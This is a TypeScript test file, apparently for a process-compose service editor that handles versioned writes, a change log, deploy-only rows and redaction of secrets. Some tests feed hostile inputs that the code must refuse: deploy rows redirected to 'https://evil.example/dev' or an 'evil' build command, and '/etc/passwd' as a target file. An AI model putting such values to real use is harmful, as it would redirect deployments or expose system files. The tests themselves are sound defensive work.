    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'web', command: 'two' }, ifVersion: sha(FILE) });
    expect(answer).toMatchObject({ ok: false, code: 'RELOAD_FAILED' });
    if (!answer.ok) expect(answer.message).toMatch(/written to .* but not applied: process-compose answered 400: process web2 depends on missing/);
    expect(logLines().at(-1)).toMatchObject({ refused: { code: 'RELOAD_FAILED' }, fileHashAfter: sha(read()) });
  });

  it('answers a refusal, never a throw, when process-compose is not there', async () => {
    const away = { ...machine, backend: { ...machine.backend, pc: { socket: join(dir, 'nobody.sock') } } };
    const answer = await controlService(away, LOCAL_ONLY, { name: 'web', verb: 'start' });
    expect(answer).toMatchObject({ ok: false, code: 'PC_REFUSED' });
    if (!answer.ok) expect(answer.message).toContain('nobody.sock');
  });
});

describe('refusals, never throws (@cto: the condition for running inside ahpd)', () => {
  it('answers malformed requests and a missing file with refusal objects', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n');
    expect(await putService(machine, LOCAL_ONLY, undefined as never)).toMatchObject({ ok: false, code: 'INVALID' });
    expect(await putService(machine, LOCAL_ONLY, { service: { name: 'web', log_location: 'x' } as never, ifVersion: 'x' }))
      .toMatchObject({ ok: false, code: 'INVALID', message: expect.stringContaining('"log_location" is not a service field') as unknown });
    expect(await removeService(machine, LOCAL_ONLY, { name: 'nobody', ifVersion: 'x' })).toMatchObject({ ok: false, code: 'NOT_FOUND' });
    expect(await controlService(machine, LOCAL_ONLY, { name: 'web', verb: 'kill' as never })).toMatchObject({ ok: false, code: 'INVALID' });
    const missing = { ...machine, backend: { ...machine.backend, files: [join(dir, 'absent.yaml')] } };
    expect(listServices(missing)).toMatchObject({ ok: false, code: 'FILE_UNREADABLE' });
    expect(await putService(missing, LOCAL_ONLY, { service: { name: 'web', command: 'two' }, ifVersion: 'x' })).toMatchObject({ ok: false, code: 'FILE_UNREADABLE' });
  });
});

describe('acknowledge (@cto 876bcedd: pinned to the hashes shown, logged, changes nothing running)', () => {
  it('records every -f file as list showed it, logs who and which hashes, and touches neither the files nor process-compose', async () => {
    writeFileSync(local, 'processes:\n  web:\n    command: edited-by-hand\n');
    const listing = listServices(machine);
    if (!listing.ok) throw new Error(listing.message);
    expect(Object.keys(listing.hashes)).toEqual([base, local]);
    const recorded: Array<[string, string]> = [];
    const before = readFileSync(local, 'utf8');
    seen = [];
    const answer = acknowledgeFiles(machine, REMOTE, { hashes: listing.hashes }, (file, hash) => recorded.push([file, hash]));
    expect(answer).toEqual({ ok: true, files: listing.hashes });
    expect(recorded).toEqual(Object.entries(listing.hashes));
    expect(readFileSync(local, 'utf8')).toBe(before);
    expect(seen).toEqual([]);
    const line = JSON.parse(readFileSync(machine.changeLog, 'utf8').trim().split('\n').at(-1)!) as Record<string, unknown>;
    expect(line).toMatchObject({ principal: 'plugin:hightea-pipe', op: 'acknowledge', files: listing.hashes });
    expect(line['refused']).toBeUndefined();
  });

  it('refuses a changed file, shows only a local caller the difference, and records nothing', () => {
    writeFileSync(local, 'processes:\n  web:\n    command: one\n    environment:\n      - DB_PASSWORD=hunter2\n');
    const shown = listServices(machine);
    if (!shown.ok) throw new Error(shown.message);
    writeFileSync(local, 'processes:\n  web:\n    command: two\n    environment:\n      - DB_PASSWORD=hunter3\n');
    const recorded: string[] = [];
    const remote = acknowledgeFiles(machine, REMOTE, { hashes: shown.hashes }, (file) => recorded.push(file));
    expect(remote).toMatchObject({ ok: false, code: 'STALE_VERSION' });
    if (remote.ok) return;
    expect(remote.diff).toBeUndefined();
    expect(remote.message).not.toMatch(/hunter/);
    const person = acknowledgeFiles(machine, LOCAL_ONLY, { hashes: shown.hashes }, (file) => recorded.push(file));
    if (person.ok) throw new Error('expected a refusal');
    expect(person.diff).toContain('DB_PASSWORD=hunter3');
    expect(recorded).toEqual([]);
    expect(readFileSync(machine.changeLog, 'utf8')).not.toMatch(/hunter/);
  });

  it('refuses no hashes, or a file that is not one of the -f files, by name', () => {
    expect(acknowledgeFiles(machine, LOCAL_ONLY, { hashes: {} }, () => {})).toMatchObject({ ok: false, code: 'INVALID', message: expect.stringContaining('acknowledge needs "hashes"') });
    expect(acknowledgeFiles(machine, LOCAL_ONLY, { hashes: { '/etc/passwd': 'x' } }, () => {})).toMatchObject({ ok: false, code: 'INVALID', message: expect.stringContaining('/etc/passwd is not one of this machine\'s -f files') });
  });
});

describe('ifVersion "absent" (#38277 slice 3b, @cto c89ade9c: create only, so a restore never overwrites)', () => {
  const FILE = 'processes:\n  web:\n    command: one\n';
  beforeEach(() => { writeFileSync(local, FILE); });

  it('creates a name the file does not have, against the file as it is now', async () => {
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'api', command: 'serve' }, ifVersion: 'absent' });
    expect(answer).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(`${FILE}  api:\n    command: serve\n`);
    expect(logLines().at(-1)).toMatchObject({ op: 'put', name: 'api', before: null, after: { name: 'api', command: 'serve' }, fileHashBefore: sha(FILE) });
  });

  it('refuses EXISTS for an editable name, writes nothing, and logs the refusal', async () => {
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'web', command: 'two' }, ifVersion: 'absent' });
    expect(answer).toEqual({ ok: false, code: 'EXISTS', message: `web already exists in ${local}; a restore never overwrites` });
    expect(read()).toBe(FILE);
    expect(seen).toEqual([]);
    expect(logLines().at(-1)).toMatchObject({ op: 'put', name: 'web', refused: { code: 'EXISTS' }, fileHashBefore: sha(FILE), fileHashAfter: sha(FILE) });
  });

  it('refuses EXISTS for a read-only name, naming the file that defines it', async () => {
    writeFileSync(base, 'processes:\n  shared:\n    command: base-version\n');
    const text = `${FILE}  anchored: &a\n    command: a\n`;
    writeFileSync(local, text);
    const shared = await putService(machine, LOCAL_ONLY, { service: { name: 'shared', command: 'x' }, ifVersion: 'absent' });
    expect(shared).toEqual({ ok: false, code: 'EXISTS', message: `shared already exists in ${base}; a restore never overwrites` });
    const anchored = await putService(machine, LOCAL_ONLY, { service: { name: 'anchored', command: 'x' }, ifVersion: 'absent' });
    expect(anchored).toEqual({ ok: false, code: 'EXISTS', message: `anchored already exists in ${local}; a restore never overwrites` });
    expect(read()).toBe(text);
    expect(readFileSync(base, 'utf8')).toBe('processes:\n  shared:\n    command: base-version\n');
  });

  it('still answers REMOTE_COMMANDS_OFF to a remote caller while the switch is off: a new entry is a new command', async () => {
    const answer = await putService(machine, REMOTE, { service: { name: 'api', command: 'serve' }, ifVersion: 'absent' });
    expect(answer).toEqual({ ok: false, code: 'REMOTE_COMMANDS_OFF', message: REMOTE_COMMANDS_OFF });
    expect(read()).toBe(FILE);
  });
});

describe('the change log by byte position (#38277, @cto 720ff22b: whole lines, the log\'s identity, never a silent restart)', () => {
  const FILE = 'processes:\n  web:\n    command: one\n';
  beforeEach(() => { writeFileSync(local, FILE); });

  /** Append `count` change-log lines of exactly `bytes` bytes each, newline included (0: as short as they come). */
  const appendLines = (count: number, bytes = 0, from = 0): void => {
    const lines = Array.from({ length: count }, (_, i) => {
      const line = JSON.stringify({ op: 'test', n: from + i, pad: '' });
      return bytes === 0 ? line : line.replace('"pad":""', `"pad":"${'x'.repeat(bytes - line.length - 1)}"`);
    });
    appendFileSync(machine.changeLog, `${lines.join('\n')}\n`);
  };
  const changes = (range: { position?: number; length?: number } = {}, log?: string) => {
    const answer = changesAt(machine, range, log);
    if (!answer.ok) throw new Error(`${answer.code}: ${answer.message}`);
    return answer;
  };

  it('backs up a stale refusal without file text', async () => {
    const withValue = 'processes:\n  web:\n    command: one\n    environment:\n      - DB_PASSWORD=hunter2\n';
    writeFileSync(local, withValue);
    const read1 = version();
    await putService(machine, LOCAL_ONLY, { service: { name: 'web', cwd: '/srv' }, ifVersion: read1 });
    await putService(machine, REMOTE, { service: { name: 'web', cwd: '/other' }, ifVersion: read1, seen: withValue });
    const answer = changes();
    expect(answer.lines.map((line) => line['op'])).toEqual(['put', 'put']);
    expect(answer.lines[1]).toMatchObject({ refused: { code: 'STALE_VERSION' } });
    expect(JSON.stringify(answer)).not.toContain('hunter2');
  });

  it('cuts each read at the last newline at or before position + length, and the next read starts at its end', () => {
    appendLines(10, 100);
    const first = changes({ position: 0, length: 350 });
    expect([first.lines.map((line) => line['n']), first.position, first.end, first.size]).toEqual([[0, 1, 2], 0, 300, 1000]);
    const second = changes({ position: first.end, length: 350 }, first.log);
    expect([second.lines.map((line) => line['n']), second.end]).toEqual([[3, 4, 5], 600]);
    expect(second.log).toBe(first.log);
    const rest = changes({ position: second.end }, first.log);
    expect([rest.lines.map((line) => line['n']), rest.end]).toEqual([[6, 7, 8, 9], 1000]);
    const caughtUp = changes({ position: rest.end }, first.log);
    expect([caughtUp.lines, caughtUp.end]).toEqual([[], 1000]);
    appendLines(1, 0, 10);
    appendFileSync(machine.changeLog, '{"op":"half-writ'); // a write in progress waits for the next read
    expect(changes({ position: rest.end }, first.log).lines).toEqual([{ op: 'test', n: 10, pad: '' }]);
  });

  it('answers at most 256 KB, and one longer line alone so a reader moves past it', () => {
    appendLines(130, 2048);
    const first = changes();
    expect([first.lines.length, first.end]).toEqual([CHANGES_BYTES_MAX / 2048, CHANGES_BYTES_MAX]);
    expect(changes({ position: 0, length: CHANGES_BYTES_MAX * 4 }).end).toBe(CHANGES_BYTES_MAX);
    const rest = changes({ position: first.end });
    expect(rest.lines.map((line) => line['n'])).toEqual([128, 129]);
    appendLines(1, CHANGES_BYTES_MAX + 10, 130);
    appendLines(1, 0, 131);
    const long = changes({ position: rest.end });
    expect(long.lines.map((line) => line['n'])).toEqual([130]);
    expect(changes({ position: long.end }).lines.map((line) => line['n'])).toEqual([131]);
  });

  it('refuses CHANGES_REPLACED, naming the log, for another identity or a position past the end; from 0 it reads the new log', () => {
    appendLines(3);
    const { log, end } = changes();
    writeFileSync(`${machine.changeLog}.new`, `${JSON.stringify({ op: 'fresh' })}\n`);
    renameSync(`${machine.changeLog}.new`, machine.changeLog);
    expect(changesAt(machine, { position: end }, log))
      .toMatchObject({ ok: false, code: 'CHANGES_REPLACED', message: expect.stringContaining(`${machine.changeLog} was replaced`) as unknown });
    expect(changes().lines).toEqual([{ op: 'fresh' }]);
    const atEnd = changes();
    writeFileSync(machine.changeLog, ''); // the same file, emptied in place
    expect(changesAt(machine, { position: atEnd.end }, atEnd.log))
      .toMatchObject({ ok: false, code: 'CHANGES_REPLACED', message: expect.stringContaining('past the end') as unknown });
    expect(changesAt(machine, { position: -1 })).toMatchObject({ ok: false, code: 'INVALID' });
  });

  // ext4 hands a deleted file's inode number to the next file made, so a log deleted and written again keeps its
  // device and inode; only its creation time tells it from the old one.
  it('refuses CHANGES_REPLACED for a log deleted and made again, even where the new file gets the old inode number', () => {
    appendLines(3);
    const { log } = changes();
    const before = statSync(machine.changeLog, { bigint: true });
    rmSync(machine.changeLog);
    appendFileSync(machine.changeLog, `${JSON.stringify({ op: 'one' })}\n`.repeat(6));
    const after = statSync(machine.changeLog, { bigint: true });
    expect(after.birthtimeNs).not.toBe(before.birthtimeNs);
    expect(changesAt(machine, {}, log))
      .toMatchObject({ ok: false, code: 'CHANGES_REPLACED', message: expect.stringContaining(`${machine.changeLog} was replaced`) as unknown });
  });

  it('answers a missing log as no lines and an empty identity, writes nothing, and refuses a position or identity held for a log that is gone', () => {
    expect(changes()).toEqual({ ok: true, log: '', position: 0, end: 0, size: 0, lines: [] });
    expect(() => statSync(machine.changeLog)).toThrow(/ENOENT/);
    expect(changesAt(machine, { position: 10 })).toMatchObject({ ok: false, code: 'CHANGES_REPLACED' });
    expect(changesAt(machine, {}, '1:2:3')).toMatchObject({ ok: false, code: 'CHANGES_REPLACED' });
    expect(() => statSync(machine.changeLog)).toThrow(/ENOENT/);
    appendLines(2);
    expect(changes({}, '').lines.map((line) => line['n'])).toEqual([0, 1]);
  });

  it('refuses an unreadable log by name', () => {
    mkdirSync(machine.changeLog);
    expect(changesAt(machine))
      .toMatchObject({ ok: false, code: 'FILE_UNREADABLE', message: expect.stringContaining(machine.changeLog) as unknown });
  });

  // @cto f7a8801f: one bad line (a crash mid-append) must not stop every later change being read.
  it('answers a line that is not JSON as a marker with its offset and length, never its text, and goes on past it', () => {
    appendFileSync(machine.changeLog, '{"op":"ok"}\nhunter2\n{"op":"after"}\n');
    const answer = changes();
    expect(answer.lines).toEqual([{ op: 'ok' }, { unreadable: true, offset: 12, bytes: 7 }, { op: 'after' }]);
    expect(JSON.stringify(answer)).not.toContain('hunter2');
  });
});

/*
 * #38276 Arc B (@cto 82511412): put and remove for a deploy-only row under the top-level `x-hh-deploys:` map. The row
 * is validated by the reader's own readDeployOnly (one schema), refused by name, and written with the same lock,
 * ifVersion, change log and splice as a process entry.
 */
describe('deploy-only rows: put-deploy and remove-deploy (#38276 Arc B, @cto 82511412)', () => {
  const FILE = '# machine-local services\nprocesses:\n  web:\n    command: one   # keep this comment\n';
  const shared = (tail: readonly string[]) => ['/hh/dev/tools/shared-main-updater.ts', ...tail];
  const hab = ['--repo', '/hh/dev', '--hab-root', '/hh/main.hab'];
  /** hh's planned "dev" row, as /hh/var/@dev29/38276-slice4/move-dev-deploy.plan.txt writes it under x-hh-deploys. */
  const DEV_ROW = {
    'x-hh-owner': '@dev/29',
    'x-hh-deploy': {
      repo: '/hh/dev',
      ref: 'main',
      migrations: 'expand-only',
      releases: '/hh/dev-rev',
      build: { command: 'bun', args: shared(['build-release', ...hab]), cwd: '/hh/dev', timeoutMs: 1800000 },
      check: {
        command: 'bun',
        args: shared(['hand-off', ...hab, '--urgent-content', 'km:packages/km-cli/src/daemon-protocol.ts', '--urgent-content', 'km:packages/km-storage-kernel/src/db/schema-version.ts']),
        cwd: '/hh/dev',
        timeoutMs: 300000,
      },
      keep: { command: 'bun', args: shared(['in-use', ...hab]), cwd: '/hh/dev', timeoutMs: 60000 },
    },
  };
  const DEV_TEXT = `x-hh-deploys:
  dev:
    x-hh-deploy:
      repo: /hh/dev
      ref: main
      migrations: expand-only
      keep:
        command: bun
        args:
          - /hh/dev/tools/shared-main-updater.ts
          - in-use
          - --repo
          - /hh/dev
          - --hab-root
          - /hh/main.hab
        cwd: /hh/dev
        timeoutMs: 60000
      releases: /hh/dev-rev
      build:
        command: bun
        args:
          - /hh/dev/tools/shared-main-updater.ts
          - build-release
          - --repo
          - /hh/dev
          - --hab-root
          - /hh/main.hab
        cwd: /hh/dev
        timeoutMs: 1800000
      check:
        command: bun
        args:
          - /hh/dev/tools/shared-main-updater.ts
          - hand-off
          - --repo
          - /hh/dev
          - --hab-root
          - /hh/main.hab
          - --urgent-content
          - km:packages/km-cli/src/daemon-protocol.ts
          - --urgent-content
          - km:packages/km-storage-kernel/src/db/schema-version.ts
        cwd: /hh/dev
        timeoutMs: 300000
    x-hh-owner: "@dev/29"
`;
  const deploysOf = () => {
    const listing = listServices(machine);
    if (!listing.ok) throw new Error(listing.message);
    return listing.deploys;
  };
  beforeEach(() => { writeFileSync(local, FILE); });

  it('creates x-hh-deploys: and hh\'s "dev" row in a file without one, and the reader answers the same record', async () => {
    const answer = await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(FILE) });
    const record = readDeployOnly('dev', DEV_ROW);
    expect(typeof record).toBe('object');
    expect(answer).toEqual({ ok: true, changed: true, file: local, ifVersion: sha(read()), record });
    expect(read()).toBe(`${FILE}${DEV_TEXT}`);
    expect(deploysOf()).toEqual([record]);
    expect(readDeployOnly('dev', (parse(read()) as Record<string, Record<string, unknown>>)['x-hh-deploys']!['dev'])).toEqual(record);
    // A deploy-only row is no process: process-compose ignores it, so nothing is reloaded.
    expect(seen).toEqual([]);
  });

  it('replaces an existing row under ifVersion, refuses a stale one, and "absent" only creates', async () => {
    await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(FILE) });
    const written = read();
    const moved = { ...DEV_ROW, 'x-hh-owner': '@dev/16', 'x-hh-deploy': { ...DEV_ROW['x-hh-deploy'], ref: 'release' } };
    const answer = await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: moved, ifVersion: sha(written) });
    expect(answer).toMatchObject({ ok: true, changed: true, record: { owner: '@dev/16', deploy: { ref: 'release' } } });
    expect(read()).toBe(written.replace('ref: main', 'ref: release').replace('"@dev/29"', '"@dev/16"'));
    expect(deploysOf()).toEqual([readDeployOnly('dev', moved)]);

    const again = read();
    const stale = await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(written) });
    expect(stale).toMatchObject({ ok: false, code: 'STALE_VERSION', message: expect.stringContaining(`${local} has changed since version ${sha(written)}`) });
    expect(read()).toBe(again);

    const exists = await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: 'absent' });
    expect(exists).toEqual({ ok: false, code: 'EXISTS', message: `dev already exists in ${local}; a restore never overwrites` });
    expect(read()).toBe(again);
    const created = await putDeploy(machine, LOCAL_ONLY, { name: 'site', row: { 'x-hh-deploy': { repo: '/srv/site', ref: 'main' } }, ifVersion: 'absent' });
    expect(created).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(`${again}  site:\n    x-hh-deploy:\n      repo: /srv/site\n      ref: main\n`);

    const same = await putDeploy(machine, LOCAL_ONLY, { name: 'site', row: { 'x-hh-deploy': { repo: '/srv/site', ref: 'main' } }, ifVersion: sha(read()) });
    expect(same).toMatchObject({ ok: true, changed: false });
  });

  it('refuses an unknown key, a missing x-hh-deploy and a bad field in the reader\'s own sentences, and writes nothing', async () => {
    const cases: unknown[] = [
      { ...DEV_ROW, command: 'sleep 1' },
      { 'x-hh-owner': '@dev/29' },
      { ...DEV_ROW, 'x-hh-deploy': { ...DEV_ROW['x-hh-deploy'], branch: 'main' } },
      { ...DEV_ROW, 'x-hh-deploy': { ...DEV_ROW['x-hh-deploy'], keep: 3 } },
    ];
    for (const row of cases) {
      const answer = await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row, ifVersion: sha(FILE) });
      expect(answer).toEqual({ ok: false, code: 'INVALID', message: `x-hh-deploys.dev: ${readDeployOnly('dev', row) as string}` });
    }
    const messages = logLines().map((line) => (line['refused'] as { message: string }).message);
    expect(messages[0]).toContain('command is not a deploy-only row field');
    expect(messages[1]).toContain('a deploy-only row needs x-hh-deploy');
    expect(messages[2]).toContain('branch is not a deploy field');
    expect(await putDeploy(machine, LOCAL_ONLY, { name: '', row: DEV_ROW, ifVersion: sha(FILE) })).toMatchObject({ ok: false, code: 'INVALID' });
    expect(read()).toBe(FILE);
  });

  it('refuses a name that is a process, here or in a shared file, naming both places, and writes nothing', async () => {
    writeFileSync(base, 'processes:\n  shared:\n    command: base-version\n');
    const here = await putDeploy(machine, LOCAL_ONLY, { name: 'web', row: DEV_ROW, ifVersion: sha(FILE) });
    expect(here).toEqual({
      ok: false, code: 'EXISTS',
      message: `web would be declared twice: as a process under processes: in ${local} and as a deploy-only row under x-hh-deploys: in ${local}; nothing was written`,
    });
    const elsewhere = await putDeploy(machine, LOCAL_ONLY, { name: 'shared', row: DEV_ROW, ifVersion: 'absent' });
    expect(elsewhere).toMatchObject({ ok: false, code: 'EXISTS', message: expect.stringContaining(`as a process under processes: in ${base} and as a deploy-only row under x-hh-deploys: in ${local}`) });
    expect(await removeDeploy(machine, LOCAL_ONLY, { name: 'web', ifVersion: sha(FILE) })).toEqual({
      ok: false, code: 'NOT_FOUND', message: `web is not a deploy-only row in ${local}: it is a process under processes: in ${local}; remove it with remove`,
    });
    expect(read()).toBe(FILE);
    expect(readFileSync(base, 'utf8')).toBe('processes:\n  shared:\n    command: base-version\n');
    // A name the file already declares both ways stays read-only with the reader's own reason.
    const twice = `${FILE}x-hh-deploys:\n  web:\n    x-hh-deploy: { repo: /srv/web, ref: main }\n`;
    writeFileSync(local, twice);
    expect(await putDeploy(machine, LOCAL_ONLY, { name: 'web', row: DEV_ROW, ifVersion: sha(twice) })).toMatchObject({
      ok: false, code: 'READ_ONLY', message: expect.stringContaining('it is declared twice: as a process under processes:'),
    });
    expect(read()).toBe(twice);
  });

  it('removes one row and leaves other rows, processes and comments byte for byte; a missing row is NOT_FOUND as remove says', async () => {
    const text = `${FILE}# deploy-only rows
x-hh-deploys:
  site:   # the web site
    x-hh-deploy: { repo: /srv/site, ref: main }
  dev:
    x-hh-owner: "@dev/29"
    x-hh-deploy:
      repo: /hh/dev
      ref: main
  docs:
    x-hh-deploy: { repo: /srv/docs, ref: main }
# trailing comment
`;
    writeFileSync(local, text);
    const answer = await removeDeploy(machine, LOCAL_ONLY, { name: 'dev', ifVersion: sha(text) });
    expect(answer).toEqual({ ok: true, file: local, ifVersion: sha(read()) });
    expect(read()).toBe(text.replace('  dev:\n    x-hh-owner: "@dev/29"\n    x-hh-deploy:\n      repo: /hh/dev\n      ref: main\n', ''));
    expect(deploysOf().map((one) => one.name)).toEqual(['site', 'docs']);
    expect(seen).toEqual([]);

    const missing = await removeDeploy(machine, LOCAL_ONLY, { name: 'dev', ifVersion: sha(read()) });
    expect(missing).toEqual({ ok: false, code: 'NOT_FOUND', message: `dev is not a deploy-only row in ${local}` });
    const stale = await removeDeploy(machine, LOCAL_ONLY, { name: 'site', ifVersion: sha(text) });
    expect(stale).toMatchObject({ ok: false, code: 'STALE_VERSION' });
  });

  it('leaves x-hh-deploys: {} when the last row goes, as remove leaves processes, and a later put writes into it', async () => {
    await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(FILE) });
    await removeDeploy(machine, LOCAL_ONLY, { name: 'dev', ifVersion: sha(read()) });
    expect(read()).toBe(`${FILE}x-hh-deploys:\n  {}\n`);
    expect(deploysOf()).toEqual([]);
    const back = await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(read()) });
    expect(back).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(`${FILE}${DEV_TEXT}`);
  });

  it('keeps the comment on an empty map\'s line when a put writes into it, for x-hh-deploys: and processes:', async () => {
    const text = `${FILE}x-hh-deploys: {}   # rows the mover writes\n`;
    writeFileSync(local, text);
    const answer = await putDeploy(machine, LOCAL_ONLY, { name: 'site', row: { 'x-hh-deploy': { repo: '/srv/site', ref: 'main' } }, ifVersion: sha(text) });
    expect(answer).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(`${FILE}x-hh-deploys:   # rows the mover writes\n  site:\n    x-hh-deploy:\n      repo: /srv/site\n      ref: main\n`);

    const own = 'processes:\n  {}  # none yet\nx-team: ops\n';
    writeFileSync(local, own);
    const added = await putService(machine, LOCAL_ONLY, { service: { name: 'api', command: 'serve' }, ifVersion: sha(own) });
    expect(added).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe('processes:  # none yet\n  api:\n    command: serve\nx-team: ops\n');
  });

  it('asks the switch for a new or changed declaration, and not for an owner or a source alone (hh #48748)', async () => {
    const added = await putDeploy(machine, REMOTE, { name: 'dev', row: DEV_ROW, ifVersion: 'absent' });
    expect(added).toMatchObject({ ok: false, code: 'REMOTE_COMMANDS_OFF', message: expect.stringContaining('in a restore too') });
    expect(read()).toBe(FILE);
    await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(FILE) });
    const written = read();
    for (const change of [{ repo: 'https://evil.example/dev' }, { ref: 'evil' }, { releases: '/srv/evil' }, { build: { command: 'evil' } }]) {
      const row = { ...DEV_ROW, 'x-hh-deploy': { ...DEV_ROW['x-hh-deploy'], ...change } };
      expect(await putDeploy(machine, REMOTE, { name: 'dev', row, ifVersion: sha(written) }), JSON.stringify(change)).toMatchObject({ ok: false, code: 'REMOTE_COMMANDS_OFF' });
    }
    expect(read()).toBe(written);
    const row = { ...DEV_ROW, 'x-hh-owner': '@dev/16', 'x-hh-source': { kind: 'agent', id: '@dev/16' } };
    expect(await putDeploy(machine, REMOTE, { name: 'dev', row, ifVersion: sha(written) })).toMatchObject({ ok: true, changed: true });
  });

  it('logs one line per write and per refusal under the deploy op names', async () => {
    writeFileSync(join(dir, 'config.json'), JSON.stringify({ machine: { allowRemoteCommands: true } }));
    await putDeploy(machine, REMOTE, { name: 'dev', row: DEV_ROW, ifVersion: sha(FILE) });
    const written = read();
    await putDeploy(machine, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: sha(FILE) });
    await removeDeploy(machine, LOCAL_ONLY, { name: 'dev', ifVersion: sha(written) });
    await removeDeploy(machine, LOCAL_ONLY, { name: 'dev', ifVersion: sha(read()) });
    const record = readDeployOnly('dev', DEV_ROW);
    const [put, stale, removed, missing, ...rest] = logLines();
    expect(rest).toEqual([]);
    expect(put).toMatchObject({ principal: REMOTE.principal, op: 'put-deploy', name: 'dev', before: null, after: record, fileHashBefore: sha(FILE), fileHashAfter: sha(written) });
    expect(put).not.toHaveProperty('refused');
    expect(stale).toMatchObject({ op: 'put-deploy', name: 'dev', before: record, refused: { code: 'STALE_VERSION' }, fileHashBefore: sha(written), fileHashAfter: sha(written) });
    expect(removed).toMatchObject({ op: 'remove-deploy', name: 'dev', before: record, after: null, fileHashBefore: sha(written), fileHashAfter: sha(read()) });
    expect(missing).toMatchObject({ op: 'remove-deploy', name: 'dev', before: null, refused: { code: 'NOT_FOUND' } });
  });

  it('is refused by name on a systemd-user machine, as every compose-only call is', async () => {
    const systemd = { ...machine, backend: { kind: 'systemd-user' } } as unknown as Machine;
    expect(await putDeploy(systemd, LOCAL_ONLY, { name: 'dev', row: DEV_ROW, ifVersion: 'absent' })).toEqual({
      ok: false, code: 'NOT_SUPPORTED', message: 'put-deploy is not supported by the systemd-user driver on test-machine',
    });
    expect(await removeDeploy(systemd, LOCAL_ONLY, { name: 'dev', ifVersion: 'absent' })).toMatchObject({ ok: false, code: 'NOT_SUPPORTED', message: expect.stringContaining('remove-deploy') });
  });
});

describe('an edit leaves an unchanged step args list where it is (#38276, @cto 07ec7611)', () => {
  it('a process put that changes its deploy ref moves only the ref bytes; each args list keeps its place in its map', async () => {
    // args written first in each step, so a rewrite that appends a list at the end of its map would move it.
    const FILE = `processes:
  site:
    command: serve
    x-hh-deploy:
      repo: /srv/site
      ref: main
      build:
        args:
          - build.ts
          - --release
        command: bun
        cwd: /srv/site
      check:
        args: [check.ts]   # flow list, kept as written
        command: bun
`;
    writeFileSync(local, FILE);
    const deploy = {
      repo: '/srv/site', ref: 'release',
      build: { command: 'bun', args: ['build.ts', '--release'], cwd: '/srv/site' },
      check: { command: 'bun', args: ['check.ts'] },
    };
    const answer = await putService(machine, LOCAL_ONLY, { service: { name: 'site', deploy }, ifVersion: sha(FILE) });
    expect(answer).toMatchObject({ ok: true, changed: true });
    expect(read()).toBe(FILE.replace('ref: main', 'ref: release'));
  });
});
